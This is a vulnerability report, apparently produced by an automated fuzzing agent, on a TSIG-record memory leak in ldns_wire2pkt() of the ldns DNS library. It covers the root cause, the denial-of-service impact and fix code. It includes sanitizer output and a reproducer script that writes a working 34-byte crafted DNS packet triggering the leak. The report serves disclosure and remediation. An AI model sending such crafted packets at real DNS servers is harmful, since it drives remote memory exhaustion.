# ldns

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-401
**Upstream report**: [#317](https://github.com/NLnetLabs/ldns/issues/317)
**Evidence type**: LSAN

---


## Finding 1: ldns_wire2pkt() leaks the previous TSIG RR when a second TSIG record overwrites it (memory-exhaustion DoS)

- **Severity**: medium
- **CWE**: CWE-401
- **Sanitizer**: LeakSanitizer (AddressSanitizer)
- **Location**: `wire2host.c:479 in ldns_wire2pkt (defective setter: packet.c:691 ldns_pkt_set_tsig)`

**Root cause.** While parsing the ADDITIONAL section, ldns_wire2pkt() calls ldns_pkt_set_tsig(packet, rr) for every TSIG record (type=250) at wire2host.c:479. That setter is a bare assignment, pkt->_tsig_rr = rr (packet.c:691-694) -- it neither frees nor takes ownership of the previous _tsig_rr. So when the ADDITIONAL section holds two or more successfully-parsed TSIG records, the earlier TSIG's ldns_rr is silently overwritten and, together with its owner (the dname ldns_rdf allocated by ldns_wire2dname), loses every reference. ldns_pkt_free() only releases the last surviving _tsig_rr, so the overwritten object can never be reclaimed. A sufficiently large arcount is also required: the TSIG branch decrements arcount on every TSIG (wire2host.c:480) and the loop condition is i < arcount, so with arcount=2 only one TSIG is ever parsed (no leak -- verified as a control), whereas arcount>=3 lets the second TSIG be parsed and clobber the first.

**Impact.** Any long-running process that parses untrusted DNS wire messages with ldns_wire2pkt() (DNS servers/resolvers, proxies, gateways, DPI, packet-logging collectors) can be driven into unbounded memory growth remotely: each crafted message leaks (N-1) ldns_rr objects, where N is the number of TSIG records in its ADDITIONAL section. The 34-byte minimal message leaks 73 bytes; measured: 66 bytes -> 78 bytes, 92 bytes with 2 extra TSIGs -> 151 bytes, 92 bytes with 3 extra TSIGs -> 224 bytes. Padding the TSIG owner name to a 255-byte dname raises the per-message leak to roughly 328 bytes for roughly 289 bytes of attacker input (~1.1x -- no meaningful amplification). Sustained injection exhausts process memory and leads to OOM termination. Note this is a pure resource-exhaustion defect: the leaked pointers are irretrievably lost, so there is no UAF/double-free, no info leak and no memory corruption -- it cannot be escalated to code execution.

**Remediation.** Release or reject the duplicate TSIG in the wire2host.c TSIG branch. Minimal fix -- free the old value before overwriting:
    } else if (ldns_rr_get_type(rr) == LDNS_RR_TYPE_TSIG) {
        if (ldns_pkt_tsig(packet)) {
            ldns_rr_free(ldns_pkt_tsig(packet));   /* release the clobbered TSIG, stop the leak */
        }
        ldns_pkt_set_tsig(packet, rr);
        ldns_pkt_set_arcount(packet, ldns_pkt_arcount(packet) - 1);
    }
Stricter, spec-aligned fix (recommended) -- reject it: RFC 8945 permits at most one TSIG per message, so on a second TSIG do ldns_rr_free(rr); status = LDNS_STATUS_WIRE_INCOMPLETE_ADDITIONAL; goto status_error; (or return FORMERR). This both stops the leak and removes the ambiguity. Also document that ldns_pkt_set_tsig() does not take ownership (to prevent the same mistake at other call sites), and add an LSan regression test asserting zero leaks for messages with 2/3/4 TSIG records.

**Reproduction.**

- PoC file: `poc_tsig_leak_min.bin (34 bytes, constructed and verified by this report agent)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...

=================================================================
==2656255==ERROR: LeakSanitizer: detected memory leaks

Direct leak of 48 byte(s) in 1 object(s) allocated from:
    #0 0x5572036d1374 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x55720372b002 in ldns_rr_new /tmp/ldns-src/rr.c:33:7
    #2 0x5572037679ec in ldns_wire2rr /tmp/ldns-src/wire2host.c:325:16
    #3 0x55720376908c in ldns_wire2pkt /tmp/ldns-src/wire2host.c:459:12
    #4 0x557203713f03 in LLVMFuzzerTestOneInput /src/task/harness.c:73:9
    #5 0x557203821039 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7

Indirect leak of 24 byte(s) in 1 object(s) allocated from:
    #0 0x5572036d1374 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x557203725de1 in ldns_rdf_new_frm_data /tmp/ldns-src/rdata.c:205:8
    #2 0x55720376654d in ldns_wire2dname /tmp/ldns-src/wire2host.c:143:11
    #3 0x557203767a02 in ldns_wire2rr /tmp/ldns-src/wire2host.c:328:11
    #4 0x55720376908c in ldns_wire2pkt /tmp/ldns-src/wire2host.c:459:12
    #5 0x557203713f03 in LLVMFuzzerTestOneInput /src/task/harness.c:73:9
    #6 0x557203821039 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7

Indirect leak of 1 byte(s) in 1 object(s) allocated from:
    #0 0x5572036d1374 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x557203725df5 in ldns_rdf_new_frm_data /tmp/ldns-src/rdata.c:209:15
    #2 0x55720376654d in ldns_wire2dname /tmp/ldns-src/wire2host.c:143:11
    #3 0x557203767a02 in ldns_wire2rr /tmp/ldns-src/wire2host.c:328:11
    #4 0x55720376908c in ldns_wire2pkt /tmp/ldns-src/wire2host.c:459:12
    #5 0x557203713f03 in LLVMFuzzerTestOneInput /src/task/harness.c:73:9
    #6 0x557203821039 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7

SUMMARY: AddressSanitizer: 73 byte(s) leaked
```

**Reproducer command.**

```bash
#!/bin/bash
# ============================================================================
# standalone reproduction script -- reproduce the ldns ldns_wire2pkt() TSIG memory leak on any Linux machine
# Standalone reproducer for the ldns_wire2pkt() TSIG memory leak.
# ============================================================================
set -e
cd "$(mktemp -d)"

# ---- 1. build ldns with ASan/LSan (with debug symbols, for matching crash line numbers) ------------
git clone --depth 1 https://github.com/NLnetLabs/ldns.git ldns
cd ldns
autoreconf -fi
CC=clang CFLAGS="-g -O1 -fsanitize=address -fno-omit-frame-pointer" \
    LDFLAGS="-fsanitize=address" \
    ./configure --disable-dane-ta-usage
make -j"$(nproc)" libldns.la
cd ..

# ---- 2. write a self-contained reproducer (equivalent to the fuzz harness LLVMFuzzerTestOneInput) --
cat > repro.c <<'CEOF'
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <ldns/ldns.h>

int main(int argc, char **argv) {
    if (argc < 2) { fprintf(stderr, "usage: %s poc.bin\n", argv[0]); return 2; }
    FILE *f = fopen(argv[1], "rb");
    if (!f) { perror("fopen"); return 2; }
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    uint8_t *buf = (uint8_t *)malloc((size_t)sz);
    if (fread(buf, 1, (size_t)sz, f) != (size_t)sz) { return 2; }
    fclose(f);

    ldns_pkt *pkt = NULL;
    (void) ldns_wire2pkt(&pkt, buf, (size_t)sz);   /* untrusted DNS wire parsing entry point */
    ldns_pkt_free(pkt);                            /* correctly free the returned packet */
    free(buf);
    return 0;
}
CEOF

# ---- 3. compile the reproducer --------------------------------------------------------
clang -g -O1 -fsanitize=address -fno-omit-frame-pointer \
      -I ldns repro.c ldns/.libs/libldns.a -o repro

# ---- 4. write the 34-byte minimal PoC ------------------------------------------------
python3 - <<'PEOF'
import struct
hdr = struct.pack('!HHHHHH', 0, 0, 0, 0, 0, 3)               # arcount = 3
tsig_rr = b'\x00' + struct.pack('!HHIH', 250, 0x1013, 0, 0)  # root owner + TSIG(type=250) + rdlen=0
open('poc.bin', 'wb').write(hdr + tsig_rr * 2)
PEOF

# ---- 5. run: expect LeakSanitizer to report 73 byte(s) leaked in 3 allocation(s) ----
echo "=== reproducer output (expect LeakSanitizer report, exit code 1) ==="
ASAN_OPTIONS=detect_leaks=1 ./repro poc.bin
echo "exit code: $?"

```

---
